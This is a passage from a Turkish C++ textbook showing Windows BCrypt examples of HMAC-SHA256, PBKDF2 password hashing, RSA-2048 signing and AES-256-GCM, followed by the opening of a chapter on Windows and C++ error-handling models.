            std::cout << "  [!] Yanlis anahtarla cozuldu (padding hatasi bekleniyor)" 
                      << std::endl;
        } catch (...) {
            std::cout << "  [+] Yanlis anahtar reddedildi ✓" << std::endl;
        }
        
        // ── Güvenlik notları ──
        std::cout << "\n--- Guvenlik Notlari ---" << std::endl;
        std::cout << "  1. IV her sifreleme icin FARKLI olmali (asla tekrar kullanma!)" << std::endl;
        std::cout << "  2. CBC modu butunluk SAGLAMAZ → HMAC ekleyin veya GCM kullanin" << std::endl;
        std::cout << "  3. Anahtar BCryptGenRandom ile uretin (rand() KULLANMAYIN!)" << std::endl;
        std::cout << "  4. Anahtari bellekten silmek icin SecureZeroMemory() kullanin" << std::endl;
        
    } catch (const std::exception& e) {
        std::cerr << "[-] Hata: " << e.what() << std::endl;
        return 1;
    }
    
    return 0;
}
```

---

## 22.5 — 🏭 Proje: HMAC-SHA256 — Mesaj Bütünlüğü ve Kimlik Doğrulama

HMAC (Hash-based Message Authentication Code), bir mesajın hem **değiştirilmediğini** hem de **doğru kaynaktan geldiğini** kanıtlar.

```cpp
// hmac_auth.cpp
// Derleme: cl /EHsc /W4 /std:c++17 hmac_auth.cpp bcrypt.lib
//
// HMAC-SHA256 ile mesaj doğrulama.
// Kullanım: API isteklerinde imza, JWT token doğrulama, dosya bütünlüğü.

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <vector>
#include <string>
#include <sstream>
#include <iomanip>

#pragma comment(lib, "bcrypt.lib")
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

std::string ToHex(const std::vector<UCHAR>& data) {
    std::ostringstream hex;
    for (auto b : data)
        hex << std::setfill('0') << std::setw(2) << std::hex << (int)b;
    return hex.str();
}

// ── HMAC-SHA256 hesapla ──
// message: doğrulanacak mesaj
// key: paylaşılan gizli anahtar
std::vector<UCHAR> ComputeHMAC(const std::string& message,
                                 const std::vector<UCHAR>& key) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    // BCRYPT_ALG_HANDLE_HMAC_FLAG: HMAC modu
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM,
                                nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG);
    
    DWORD hashLen = 0, resultLen = 0;
    BCryptGetProperty(hAlg, BCRYPT_HASH_LENGTH,
                      reinterpret_cast<PUCHAR>(&hashLen),
                      sizeof(hashLen), &resultLen, 0);
    
    BCRYPT_HASH_HANDLE hHash = nullptr;
    // Anahtarı HMAC'a geçir
    BCryptCreateHash(hAlg, &hHash, nullptr, 0,
                     const_cast<PUCHAR>(key.data()),
                     static_cast<ULONG>(key.size()), 0);
    
    BCryptHashData(hHash,
                   reinterpret_cast<PUCHAR>(const_cast<char*>(message.data())),
                   static_cast<ULONG>(message.size()), 0);
    
    std::vector<UCHAR> hmac(hashLen);
    BCryptFinishHash(hHash, hmac.data(), hashLen, 0);
    
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    return hmac;
}

// ── HMAC doğrula (constant-time karşılaştırma) ──
// Timing side-channel attack'ı önlemek için TÜM byte'lar karşılaştırılır
bool VerifyHMAC(const std::string& message,
                const std::vector<UCHAR>& key,
                const std::vector<UCHAR>& expectedHmac) {
    auto computed = ComputeHMAC(message, key);
    
    if (computed.size() != expectedHmac.size()) return false;
    
    // Constant-time karşılaştırma: erken çıkış YOK!
    // Erken çıkış yaparsak, saldırgan zamanlama farkından
    // doğru HMAC'ı byte byte tahmin edebilir.
    UCHAR diff = 0;
    for (size_t i = 0; i < computed.size(); i++) {
        diff |= computed[i] ^ expectedHmac[i];
    }
    return diff == 0;
}

int main() {
    std::cout << "=== HMAC-SHA256 Demo ===" << std::endl;
    
    // Paylaşılan gizli anahtar (sunucu ve istemci bilir)
    std::vector<UCHAR> secretKey = {
        0x4B, 0x65, 0x79, 0x5F, 0x47, 0x69, 0x7A, 0x6C,
        0x69, 0x5F, 0x41, 0x6E, 0x61, 0x68, 0x74, 0x61,
        0x72, 0x5F, 0x32, 0x35, 0x36, 0x5F, 0x42, 0x69,
        0x74, 0x5F, 0x55, 0x7A, 0x75, 0x6E, 0x6C, 0x75
    };
    
    // ── 1. Mesaj imzala ──
    std::string message = "transfer:1000TL:hesap42:tarih2024";
    auto hmac = ComputeHMAC(message, secretKey);
    
    std::cout << "\n  Mesaj: \"" << message << "\"" << std::endl;
    std::cout << "  HMAC : " << ToHex(hmac) << std::endl;
    
    // ── 2. Doğrula (değiştirilmemiş mesaj) ──
    bool valid = VerifyHMAC(message, secretKey, hmac);
    std::cout << "\n  Dogrulama (orijinal): " 
              << (valid ? "GECERLI ✓" : "GECERSIZ ✗") << std::endl;
    
    // ── 3. Değiştirilmiş mesajla doğrula ──
    std::string tampered = "transfer:9999TL:hesap42:tarih2024";
    valid = VerifyHMAC(tampered, secretKey, hmac);
    std::cout << "  Dogrulama (degistirilmis): " 
              << (valid ? "GECERLI (HATA!)" : "GECERSIZ ✓ (kurcalama tespit edildi)")
              << std::endl;
    
    // ── 4. Yanlış anahtarla doğrula ──
    std::vector<UCHAR> wrongKey(32, 0xFF);
    valid = VerifyHMAC(message, wrongKey, hmac);
    std::cout << "  Dogrulama (yanlis anahtar): " 
              << (valid ? "GECERLI (HATA!)" : "GECERSIZ ✓") << std::endl;
    
    return 0;
}
```

---

## 22.6 — 🏭 Proje: PBKDF2 — Parola Güvenli Depolama

Parolalar **asla** düz SHA-256 ile hash'lenmez! Saldırgan GPU ile saniyede milyarlarca SHA-256 deneyebilir. PBKDF2, kasıtlı olarak **yavaş** çalışarak brute-force saldırısını pratik olarak imkansız kılar.

```cpp
// pbkdf2_password.cpp
// Derleme: cl /EHsc /W4 /std:c++17 pbkdf2_password.cpp bcrypt.lib
//
// PBKDF2-SHA256 ile güvenli parola hash'leme ve doğrulama.

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <vector>
#include <string>
#include <sstream>
#include <iomanip>
#include <chrono>

#pragma comment(lib, "bcrypt.lib")
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

struct PasswordHash {
    std::vector<UCHAR> salt;        // 16 byte rastgele tuz
    std::vector<UCHAR> derivedKey;  // 32 byte türetilmiş anahtar
    ULONG iterations;               // İterasyon sayısı (≥100000)
};

std::string ToHex(const std::vector<UCHAR>& d) {
    std::ostringstream h;
    for (auto b : d) h << std::setfill('0') << std::setw(2) << std::hex << (int)b;
    return h.str();
}

// ── Parola hash'le ──
PasswordHash HashPassword(const std::string& password, ULONG iterations = 100000) {
    PasswordHash result;
    result.iterations = iterations;
    
    // 1. Rastgele salt üret
    result.salt.resize(16);
    BCryptGenRandom(nullptr, result.salt.data(), 16,
                    BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    
    // 2. PBKDF2 ile anahtar türet
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM,
                                nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG);
    
    result.derivedKey.resize(32); // 256 bit çıkış
    
    NTSTATUS status = BCryptDeriveKeyPBKDF2(
        hAlg,
        reinterpret_cast<PUCHAR>(const_cast<char*>(password.data())),
        static_cast<ULONG>(password.size()),
        result.salt.data(),
        static_cast<ULONG>(result.salt.size()),
        iterations,     // İterasyon: ne kadar çoksa o kadar güvenli
        result.derivedKey.data(),
        static_cast<ULONG>(result.derivedKey.size()),
        0
    );
    
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    if (!NT_SUCCESS(status)) {
        throw std::runtime_error("PBKDF2 basarisiz");
    }
    
    return result;
}

// ── Parola doğrula ──
bool VerifyPassword(const std::string& password, const PasswordHash& stored) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM,
                                nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG);
    
    std::vector<UCHAR> computed(32);
    BCryptDeriveKeyPBKDF2(
        hAlg,
        reinterpret_cast<PUCHAR>(const_cast<char*>(password.data())),
        static_cast<ULONG>(password.size()),
        const_cast<PUCHAR>(stored.salt.data()),
        static_cast<ULONG>(stored.salt.size()),
        stored.iterations,
        computed.data(), 32, 0
    );
    
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    // Constant-time karşılaştırma
    UCHAR diff = 0;
    for (size_t i = 0; i < 32; i++) {
        diff |= computed[i] ^ stored.derivedKey[i];
    }
    return diff == 0;
}

int main() {
    std::cout << "=== PBKDF2 Parola Guvenlik ===" << std::endl;
    
    std::string password = "GucluParola123!";
    
    // ── Hash'le (kayıt sırasında) ──
    std::cout << "\n-- Parola Hash'leme --" << std::endl;
    
    auto start = std::chrono::steady_clock::now();
    auto stored = HashPassword(password, 100000);
    auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - start).count();
    
    std::cout << "  Parola     : " << password << std::endl;
    std::cout << "  Salt       : " << ToHex(stored.salt) << std::endl;
    std::cout << "  DerivedKey : " << ToHex(stored.derivedKey) << std::endl;
    std::cout << "  Iterasyon  : " << stored.iterations << std::endl;
    std::cout << "  Sure       : " << elapsed << " ms" << std::endl;
    
    // ── Doğrula (giriş sırasında) ──
    std::cout << "\n-- Parola Dogrulama --" << std::endl;
    
    bool ok1 = VerifyPassword("GucluParola123!", stored);
    std::cout << "  Dogru parola : " << (ok1 ? "GECERLI ✓" : "GECERSIZ ✗") << std::endl;
    
    bool ok2 = VerifyPassword("YanlisParola", stored);
    std::cout << "  Yanlis parola: " << (ok2 ? "GECERLI ✗" : "GECERSIZ ✓") << std::endl;
    
    bool ok3 = VerifyPassword("GucluParola123", stored);  // ! eksik
    std::cout << "  Benzer parola: " << (ok3 ? "GECERLI ✗" : "GECERSIZ ✓") << std::endl;
    
    // ── İterasyon benchmark ──
    std::cout << "\n-- Iterasyon Benchmark --" << std::endl;
    for (ULONG iter : {1000, 10000, 100000, 600000}) {
        start = std::chrono::steady_clock::now();
        HashPassword(password, iter);
        elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - start).count();
        std::cout << "  " << std::setw(7) << iter << " iter → " 
                  << std::setw(5) << elapsed << " ms" << std::endl;
    }
    
    std::cout << "\n  [+] OWASP onerisi: en az 600.000 iterasyon (2024)" << std::endl;
    std::cout << "  [+] Daha iyi alternatif: Argon2id" << std::endl;
    
    return 0;
}
```

---

## 22.7 — 🏭 Proje: RSA Dijital İmza (BCrypt)

Asimetrik kriptografide **private key ile imzala, public key ile doğrula**. Bu mekanizma, kod imzalama (Authenticode), sertifika doğrulama ve güvenli iletişimin temelidir.

```cpp
// rsa_sign.cpp
// Derleme: cl /EHsc /W4 /std:c++17 rsa_sign.cpp bcrypt.lib

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <vector>
#include <string>
#include <sstream>
#include <iomanip>

#pragma comment(lib, "bcrypt.lib")
#define NT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)

std::string ToHex(const std::vector<UCHAR>& d, size_t max = 32) {
    std::ostringstream h;
    for (size_t i = 0; i < std::min(d.size(), max); i++)
        h << std::setfill('0') << std::setw(2) << std::hex << (int)d[i];
    if (d.size() > max) h << "...";
    return h.str();
}

int main() {
    std::cout << "=== RSA-2048 Dijital Imza ===" << std::endl;

    // 1. RSA algoritma provider aç
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_RSA_ALGORITHM, nullptr, 0);

    // 2. RSA-2048 anahtar çifti üret
    std::cout << "\n  Anahtar cifti uretiliyor (2048 bit)..." << std::endl;
    BCRYPT_KEY_HANDLE hKey = nullptr;
    NTSTATUS status = BCryptGenerateKeyPair(hAlg, &hKey, 2048, 0);
    if (!NT_SUCCESS(status)) { std::cerr << "KeyPair failed" << std::endl; return 1; }

    status = BCryptFinalizeKeyPair(hKey, 0);
    if (!NT_SUCCESS(status)) { std::cerr << "Finalize failed" << std::endl; return 1; }
    std::cout << "  [+] Anahtar cifti uretildi ✓" << std::endl;

    // 3. İmzalanacak veri
    std::string message = "Bu belge Berkehan tarafindan imzalanmistir.";
    std::cout << "  Mesaj: \"" << message << "\"" << std::endl;

    // 4. Hash hesapla (SHA-256)
    BCRYPT_ALG_HANDLE hHashAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hHashAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
    BCRYPT_HASH_HANDLE hHash = nullptr;
    BCryptCreateHash(hHashAlg, &hHash, nullptr, 0, nullptr, 0, 0);
    BCryptHashData(hHash, (PUCHAR)message.data(), (ULONG)message.size(), 0);
    std::vector<UCHAR> hash(32);
    BCryptFinishHash(hHash, hash.data(), 32, 0);
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hHashAlg, 0);

    std::cout << "  SHA-256: " << ToHex(hash) << std::endl;

    // 5. İmzala (Private Key ile)
    BCRYPT_PKCS1_PADDING_INFO padInfo = {};
    padInfo.pszAlgId = BCRYPT_SHA256_ALGORITHM;

    DWORD sigLen = 0;
    BCryptSignHash(hKey, &padInfo, hash.data(), (ULONG)hash.size(),
                   nullptr, 0, &sigLen, BCRYPT_PAD_PKCS1);
    std::vector<UCHAR> signature(sigLen);
    BCryptSignHash(hKey, &padInfo, hash.data(), (ULONG)hash.size(),
                   signature.data(), sigLen, &sigLen, BCRYPT_PAD_PKCS1);

    std::cout << "  Imza   : " << ToHex(signature) << " (" << sigLen << " byte)" << std::endl;

    // 6. Doğrula (Public Key ile) — başarılı
    status = BCryptVerifySignature(hKey, &padInfo, hash.data(), (ULONG)hash.size(),
                                   signature.data(), sigLen, BCRYPT_PAD_PKCS1);
    std::cout << "\n  Dogrulama (orijinal): "
              << (NT_SUCCESS(status) ? "GECERLI ✓" : "GECERSIZ ✗") << std::endl;

    // 7. Değiştirilmiş mesajla doğrula — başarısız olmalı
    std::string tampered = "Bu belge DEGISTIRILDI.";
    BCryptOpenAlgorithmProvider(&hHashAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
    BCryptCreateHash(hHashAlg, &hHash, nullptr, 0, nullptr, 0, 0);
    BCryptHashData(hHash, (PUCHAR)tampered.data(), (ULONG)tampered.size(), 0);
    std::vector<UCHAR> badHash(32);
    BCryptFinishHash(hHash, badHash.data(), 32, 0);
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hHashAlg, 0);

    status = BCryptVerifySignature(hKey, &padInfo, badHash.data(), 32,
                                   signature.data(), sigLen, BCRYPT_PAD_PKCS1);
    std::cout << "  Dogrulama (degistirilmis): "
              << (NT_SUCCESS(status) ? "GECERLI ✗ (HATA!)" : "GECERSIZ ✓ (kurcalama tespit)")
              << std::endl;

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    return 0;
}
```

---

## 22.8 — 🏭 Proje: AES-256-GCM (AEAD — Authenticated Encryption)

GCM modu, CBC'den farklı olarak hem **şifreleme** hem **bütünlük** sağlar (Authenticated Encryption with Associated Data). Ayrı HMAC gerekmez.

```cpp
// aes_gcm.cpp
// Derleme: cl /EHsc /W4 /std:c++17 aes_gcm.cpp bcrypt.lib

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <vector>
#include <string>
#include <cstring>
#include <iomanip>

#pragma comment(lib, "bcrypt.lib")
#define NT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)

std::vector<UCHAR> GenRandom(size_t n) {
    std::vector<UCHAR> buf(n);
    BCryptGenRandom(nullptr, buf.data(), (ULONG)n, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    return buf;
}

struct GcmResult {
    std::vector<UCHAR> ciphertext;
    std::vector<UCHAR> nonce;  // 12 byte
    std::vector<UCHAR> tag;    // 16 byte (authentication tag)
};

GcmResult AesGcmEncrypt(const std::vector<UCHAR>& plain, const std::vector<UCHAR>& key) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    BCRYPT_KEY_HANDLE hKey = nullptr;
    auto keyCopy = key;
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0,
                               keyCopy.data(), (ULONG)keyCopy.size(), 0);

    auto nonce = GenRandom(12);  // GCM nonce = 12 byte (standart)
    GcmResult result;
    result.nonce = nonce;
    result.tag.resize(16);       // 128-bit auth tag

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo = {};
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = nonce.data();
    authInfo.cbNonce = 12;
    authInfo.pbTag = result.tag.data();
    authInfo.cbTag = 16;

    // GCM'de padding yok — çıktı = girdi boyutu
    DWORD outLen = 0;
    BCryptEncrypt(hKey, (PUCHAR)plain.data(), (ULONG)plain.size(),
                  &authInfo, nullptr, 0, nullptr, 0, &outLen, 0);
    result.ciphertext.resize(outLen);
    BCryptEncrypt(hKey, (PUCHAR)plain.data(), (ULONG)plain.size(),
                  &authInfo, nullptr, 0,
                  result.ciphertext.data(), outLen, &outLen, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    return result;
}

std::vector<UCHAR> AesGcmDecrypt(const GcmResult& enc, const std::vector<UCHAR>& key) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    BCRYPT_KEY_HANDLE hKey = nullptr;
    auto keyCopy = key;
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0,
                               keyCopy.data(), (ULONG)keyCopy.size(), 0);

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo = {};
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (PUCHAR)enc.nonce.data();
    authInfo.cbNonce = 12;
    authInfo.pbTag = (PUCHAR)enc.tag.data();
    authInfo.cbTag = 16;

    DWORD outLen = 0;
    std::vector<UCHAR> plain((ULONG)enc.ciphertext.size());
    NTSTATUS status = BCryptDecrypt(
        hKey, (PUCHAR)enc.ciphertext.data(), (ULONG)enc.ciphertext.size(),
        &authInfo, nullptr, 0,
        plain.data(), (ULONG)plain.size(), &outLen, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (!NT_SUCCESS(status))
        throw std::runtime_error("GCM dogrulama BASARISIZ (veri kurcalanmis!)");

    plain.resize(outLen);
    return plain;
}

int main() {
    std::cout << "=== AES-256-GCM (AEAD) ===" << std::endl;

    auto key = GenRandom(32);
    std::string msg = "GCM: hem sifreleme hem butunluk, tek adimda.";
    std::vector<UCHAR> plain(msg.begin(), msg.end());

    auto enc = AesGcmEncrypt(plain, key);
    std::cout << "  Nonce : " << enc.nonce.size() << " byte" << std::endl;
    std::cout << "  Tag   : " << enc.tag.size() << " byte" << std::endl;
    std::cout << "  Cipher: " << enc.ciphertext.size() << " byte" << std::endl;

    // Başarılı çözme
    auto dec = AesGcmDecrypt(enc, key);
    std::string decStr(dec.begin(), dec.end());
    std::cout << "  Cozulen: \"" << decStr << "\"" << std::endl;
    std::cout << "  Eslesme: " << (plain == dec ? "✓" : "✗") << std::endl;

    // Kurcalama testi — ciphertext'in bir byte'ını değiştir
    std::cout << "\n  Kurcalama testi:" << std::endl;
    auto tampered = enc;
    tampered.ciphertext[0] ^= 0xFF;
    try {
        AesGcmDecrypt(tampered, key);
        std::cout << "  [!] Kurcalama TESPIT EDILEMEDI (hata!)" << std::endl;
    } catch (const std::exception& e) {
        std::cout << "  [+] " << e.what() << " ✓" << std::endl;
    }

    std::cout << "\n  CBC vs GCM:" << std::endl;
    std::cout << "    CBC: Sadece sifreleme. Butunluk icin ayri HMAC gerekir." << std::endl;
    std::cout << "    GCM: Sifreleme + butunluk TEK islemde. Modern standart." << std::endl;
    return 0;
}
```

---

## 22.9 — Bölüm Özeti

| Proje | Teknik | Sektörel Karşılık |
|-------|--------|-------------------|
| `sha256_hasher.cpp` | SHA-256/512 hash, streaming, avalanche | Forensic, malware imza DB |
| `aes_crypto.cpp` | AES-256-CBC şifreleme/çözme | Veri şifreleme |
| `hmac_auth.cpp` | HMAC-SHA256, constant-time karşılaştırma | API güvenliği, JWT |
| `pbkdf2_password.cpp` | PBKDF2-SHA256, salt, iterasyon | Parola depolama |
| `rsa_sign.cpp` | RSA-2048 imza/doğrulama | Kod imzalama, sertifika |
| `aes_gcm.cpp` | AES-256-GCM (AEAD) | Modern şifreleme standardı |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Secure File Vault" (Orta — Checkpoint Projesi)

Tüm bölüm tekniklerini birleştiren dosya kasası:
- `encrypt <dosya> <parola>` → PBKDF2 ile anahtar türet → AES-256-GCM ile şifrele
- `decrypt <dosya.enc> <parola>` → Çöz ve bütünlük doğrula
- `sign <dosya>` → RSA-2048 ile dijital imza oluştur
- `verify <dosya> <imza>` → İmzayı doğrula
- Dosya formatı: `[salt:16][nonce:12][tag:16][ciphertext]`

### Ödev 2: "Password Manager" (İleri)

Basit bir parola yöneticisi:
- Master parola → PBKDF2 → AES-256-GCM ile tüm kayıtları şifrele
- Servis adı, kullanıcı, parola üçlüsünü kaydet/listele/sil
- Rastgele güçlü parola üreteci (BCryptGenRandom)

### Ödev 3: "TLS Handshake Simülasyonu" (İleri)

RSA + AES-GCM + HMAC birleştirerek basitleştirilmiş TLS handshake:
1. Sunucu RSA public key gönderir
2. İstemci rastgele AES key üretir, RSA ile şifreler, gönderir
3. İki taraf AES-GCM ile güvenli iletişim kurar

---

*Sonraki Bölüm: **Bölüm 23 — Error Handling ve Exception Safety: RAII, noexcept, std::expected ve Defensive Programming***


# BÖLÜM 23: Error Handling Stratejileri — Return Code, Exception, std::expected ve Defensive Programming

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Hata yönetimi yazmak sıkıcıdır. Ama hata yönetimi yazmayan kodun debug'ını yapmak cehennemdir."*

---

## 23.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 7 (Exception Handling — SEH/VEH), Bölüm 8 (Windows API), Bölüm 19 (RAII)

- C++ ve Windows'ta kullanılan **4 farklı hata yönetim modeli** ve her birinin trade-off'ları
- **Exception safety guarantee** seviyeleri ve RAII ile nasıl sağlanır
- `std::expected<T,E>` (C++23) ile modern hata yönetimi
- Windows API'lerinde **NTSTATUS**, **HRESULT**, **GetLastError** stratejileri
- **Defensive programming** teknikleri: assert, contract, pre/post condition
- Production-grade error handling pattern'leri (Result type, error chain)

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümdeki tüm kod C++17/20/23 standartlarına uyar. Hata yönetimi, RAII ile birleştirildiğinde kaynak sızıntısını imkansız kılar.

---

## 23.1 — Dört Hata Yönetim Modeli

### 🏘️ Köylü Mantığı

Bir restoranda yemek sipariş ettin. Dört farklı "hata bildirme" yöntemi var:

1. **Return code:** Garson geri gelip "yemek bitti" der — sen kontrol etmelisin
2. **Exception:** Garson tabağı masaya fırlatır — yakalamak zorundasın, yoksa restoran kapanır
3. **Callback/errno:** Garson bir not bırakır panoya — sen panoya bakmazsan haberin olmaz
4. **Expected/Optional:** Garson ya tabağı ya da "neden yok" notunu getirir — ikisi tek pakette

### 🔬 Teknik Derinlik

```cpp
// ═══ MODEL 1: Return Code (C tarzı) ═══
// Avantaj: Sıfır overhead, kontrol akışı açık
// Dezavantaj: Kolayca görmezden gelinir, out-param gerektirir
BOOL success = CreateDirectoryA("C:\\test", nullptr);
if (!success) {
    DWORD err = GetLastError();
    // ERR ile ne yapılacağına çağıran karar verir
}

// ═══ MODEL 2: Exception (C++ tarzı) ═══
// Avantaj: Görmezden gelinemez, hata bilgisi zengin
// Dezavantaj: Performans maliyeti (throw anında), kontrol akışı karmaşık
try {
    auto file = OpenFileOrThrow("data.txt");
    auto data = file.ReadAll();  // Exception fırlatabilir
    Process(data);               // Exception fırlatabilir
} catch (const FileNotFoundError& e) {
    // Spesifik hata
} catch (const std::exception& e) {
    // Genel hata
}
// RAII: file scope'tan çıkınca otomatik kapanır ✓

// ═══ MODEL 3: errno / GetLastError (Global state) ═══
// Avantaj: Basit, C uyumlu
// Dezavantaj: Thread-safety problemi (errno thread-local ama hâlâ riskli)
FILE* f = fopen("data.txt", "r");
if (!f) {
    int err = errno;  // HEMEN oku, başka çağrı üzerine yazar!
}

// ═══ MODEL 4: std::expected<T,E> (C++23, Modern) ═══
// Avantaj: Hata ve değer tek pakette, görmezden gelinemez, exception yok
// Dezavantaj: C++23 gerektirir, iç içe kullanımda verbose olabilir
std::expected<FileData, Error> result = ReadFile("data.txt");
if (result) {
    Process(*result);            // Başarılı: değere eriş
} else {
    HandleError(result.error()); // Başarısız: hataya eriş
}
```

### Hangisini Ne Zaman Kullanmalı?

| Model | Ne Zaman | Örnek |
|-------|----------|-------|
| Return code | C API, performans-kritik sıcak yol, kernel kodu | Windows API, syscall |
| Exception | Recovery mümkün, hata nadir, zengin bilgi lazım | Dosya/ağ IO, parse |
| errno/GetLastError | C interop, legacy kod | POSIX, Win32 |
| `std::expected` | Modern C++23, hata sık olabilir, exception istenmiyor | Parser, validator |

---

## 23.2 — Windows Hata Kodları: NTSTATUS, HRESULT, Win32 Error

### 🔬 Teknik Derinlik

```
Windows'ta 3 farklı hata kodu sistemi var:

1. Win32 Error Code (DWORD):
   GetLastError() ile alınır
   0 = başarılı, ≠0 = hata
   Örnekler: ERROR_FILE_NOT_FOUND (2), ERROR_ACCESS_DENIED (5)

2. NTSTATUS (LONG / 32-bit):
   NT native API'lerden döner
   Bit düzeni: [Severity:2][Customer:1][Facility:12][Code:16]
   0x00000000 = STATUS_SUCCESS
   0xC0000005 = STATUS_ACCESS_VIOLATION
   0xC0000022 = STATUS_ACCESS_DENIED
   NT_SUCCESS(s) = (s >= 0)

3. HRESULT (LONG / 32-bit):
   COM ve DirectX'ten döner
   Bit düzeni: [Severity:1][Reserved:4][Facility:11][Code:16]
   S_OK = 0, S_FALSE = 1 (başarılı ama...)
   E_FAIL = 0x80004005, E_OUTOFMEMORY = 0x8007000E
   SUCCEEDED(hr) / FAILED(hr) makroları

Dönüşüm:
   NTSTATUS → Win32: RtlNtStatusToDosError()
   Win32 → HRESULT: HRESULT_FROM_WIN32()
   HRESULT → Win32: HRESULT_CODE() (sadece FACILITY_WIN32 için)
```

### 📌 Mini Örnek: Hata Kodu Çevirici

```cpp
// error_translator.cpp
// Derleme: cl /EHsc /W4 /std:c++17 error_translator.cpp

#include <Windows.h>
#include <iostream>
#include <string>
#include <iomanip>

// Win32 hata kodunu insan okunabilir mesaja çevir
std::string Win32ErrorToString(DWORD errorCode) {
    char* msgBuf = nullptr;
    DWORD size = FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM |
        FORMAT_MESSAGE_IGNORE_INSERTS,
        nullptr, errorCode,
        MAKELANGID(LANG_ENGLISH, SUBLANG_DEFAULT),
        reinterpret_cast<LPSTR>(&msgBuf), 0, nullptr);
    
    std::string msg = (size > 0) ? std::string(msgBuf, size) : "(bilinmeyen hata)";
    LocalFree(msgBuf);  
    // Sondaki \r\n temizle
    while (!msg.empty() && (msg.back()=='\n' || msg.back()=='\r')) msg.pop_back();
    return msg;
}

// NTSTATUS'u açıkla
void ExplainNtStatus(LONG status) {
    uint32_t severity = (status >> 30) & 0x3;
    uint32_t facility = (status >> 16) & 0xFFF;
    uint32_t code     = status & 0xFFFF;
    
    const char* sevStr[] = {"SUCCESS", "INFORMATIONAL", "WARNING", "ERROR"};
    
    std::cout << "  NTSTATUS 0x" << std::hex << std::setfill('0') << std::setw(8)
              << static_cast<uint32_t>(status) << std::dec << std::endl;
    std::cout << "    Severity: " << sevStr[severity] << std::endl;
    std::cout << "    Facility: 0x" << std::hex << facility << std::dec << std::endl;
    std::cout << "    Code    : 0x" << std::hex << code << std::dec << std::endl;
}

int main() {
    std::cout << "=== Windows Hata Kodu Cevirici ===" << std::endl;
    
    // Win32 hata kodları
    std::cout << "\n-- Win32 Error Codes --" << std::endl;
    DWORD codes[] = {0, 2, 5, 32, 87, 122, 1314};
    for (DWORD c : codes) {
        std::cout << "  [" << std::setw(5) << c << "] " 
                  << Win32ErrorToString(c) << std::endl;
    }
    
    // NTSTATUS
    std::cout << "\n-- NTSTATUS --" << std::endl;
    ExplainNtStatus(0x00000000); // STATUS_SUCCESS
    ExplainNtStatus(0xC0000005); // STATUS_ACCESS_VIOLATION
    ExplainNtStatus(0xC0000022); // STATUS_ACCESS_DENIED
    
    // HRESULT ↔ Win32
    std::cout << "\n-- HRESULT <-> Win32 --" << std::endl;
    HRESULT hr = HRESULT_FROM_WIN32(ERROR_FILE_NOT_FOUND);
    std::cout << "  ERROR_FILE_NOT_FOUND → HRESULT: 0x" << std::hex << hr << std::endl;
    std::cout << "  HRESULT_CODE()       → " << std::dec << HRESULT_CODE(hr) << std::endl;
    std::cout << "  SUCCEEDED(hr)        → " << (SUCCEEDED(hr) ? "yes" : "no") << std::endl;
    std::cout << "  FAILED(hr)           → " << (FAILED(hr) ? "yes" : "no") << std::endl;
    
    // Gerçek API hatası
